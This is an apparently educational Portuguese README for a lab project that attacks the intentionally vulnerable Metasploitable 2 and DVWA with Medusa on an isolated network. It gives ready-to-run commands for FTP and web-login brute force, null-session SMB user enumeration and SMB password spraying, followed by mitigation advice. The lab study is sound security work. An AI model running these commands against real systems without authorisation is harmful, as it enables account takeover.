[README.md](https://github.com/user-attachments/files/36561597/README.md)
# 🔐 Brute Force Lab — Medusa + Kali Linux + Metasploitable 2

![Status](https://img.shields.io/badge/status-concluído-brightgreen)
![Ambiente](https://img.shields.io/badge/ambiente-laboratório_isolado-blue)
![Licença](https://img.shields.io/badge/uso-educacional-orange)

Projeto prático de pentest realizado em ambiente controlado, utilizando **Kali Linux** e a ferramenta **Medusa** contra uma máquina intencionalmente vulnerável (**Metasploitable 2**), com o objetivo de simular ataques de força bruta e password spraying, e propor medidas de mitigação.

> ⚠️ **Aviso**: este projeto foi executado **exclusivamente em laboratório isolado (VirtualBox, rede host-only)**, usando máquinas intencionalmente vulneráveis criadas para fins educacionais. Nenhuma técnica aqui deve ser aplicada contra sistemas ou redes sem autorização explícita. Testes de segurança não autorizados são ilegais.

---

## 🎯 Objetivos

- Executar ataque de força bruta em serviço **FTP**
- Automatizar tentativas de login em formulário web (**DVWA**)
- Realizar **password spraying** em **SMB** com enumeração prévia de usuários
- Documentar comandos, resultados e validações
- Propor recomendações de mitigação para cada cenário

---

## 🧪 Ambiente utilizado

| Componente | Detalhe |
|---|---|
| Hypervisor | Oracle VirtualBox |
| Atacante | Kali Linux |
| Alvo | Metasploitable 2 |
| Rede | Host-only (isolada da internet) |
| Ferramenta principal | [Medusa](https://github.com/jmk-foofus/medusa) |
| Apoio | `nmap`, `rpcclient`, `enum4linux`, DVWA |

---

## 📁 Estrutura do repositório

```
.
├── README.md
├── relatorio/
│   └── Relatorio_Brute_Force_Medusa_Kali_ENVIAR.docx
├── wordlists/
│   ├── usuarios.txt
│   ├── senhas.txt
│   └── usuarios_smb.txt
├── logs/
│   ├── ftp_resultado.log
│   ├── dvwa_resultado.log
│   └── smb_resultado.log
└── evidencias/
    └── (prints/screenshots das validações)
```

---

## 🧩 Cenários testados

### 1. Força bruta em FTP
```bash
medusa -h <IP_METASPLOITABLE> \
  -U wordlists/usuarios.txt \
  -P wordlists/senhas.txt \
  -M ftp -t 4 -f \
  -O logs/ftp_resultado.log
```

### 2. Automação de login no DVWA (formulário web)
```bash
medusa -h <IP_METASPLOITABLE> \
  -U wordlists/usuarios.txt \
  -P wordlists/senhas.txt \
  -M web-form \
  -m FORM:"/dvwa/login.php:username=^USER^&password=^PASS^&Login=Login:F=Login failed" \
  -t 4 -O logs/dvwa_resultado.log
```

### 3. Password spraying em SMB (com enumeração de usuários)
```bash
# Enumeração
rpcclient -U "" -N <IP_METASPLOITABLE> -c "enumdomusers"
enum4linux -U <IP_METASPLOITABLE>

# Spraying
medusa -h <IP_METASPLOITABLE> \
  -U wordlists/usuarios_smb.txt \
  -p "123456" \
  -M smbnt -t 2 -f \
  -O logs/smb_resultado.log
```

📄 Comandos completos, resultados, validações e evidências estão no relatório: [`Relatorio_Brute_Force_Medusa_Kali_ENVIAR.docx`](./relatorio/Relatorio_Brute_Force_Medusa_Kali_ENVIAR.docx)

---

## 🛡️ Principais recomendações de mitigação

- Bloqueio de conta após N tentativas falhas (fail2ban / políticas PAM)
- Desabilitar FTP não criptografado → migrar para SFTP/FTPS
- Autenticação multifator (MFA) em serviços críticos
- Rate limiting e CAPTCHA em formulários de login
- Desabilitar sessões nulas SMB (`restrict anonymous`) e segmentar a rede
- Política de senhas fortes + monitoramento via SIEM/logs centralizados

---

## 📚 Referências

- [Medusa — GitHub](https://github.com/jmk-foofus/medusa)
- [Metasploitable 2 — Rapid7](https://docs.rapid7.com/metasploit/metasploitable-2/)
- [DVWA — Damn Vulnerable Web Application](https://github.com/digininja/DVWA)

---

## 👤 Autor

Projeto desenvolvido para fins de estudo em segurança ofensiva / análise de vulnerabilidades.
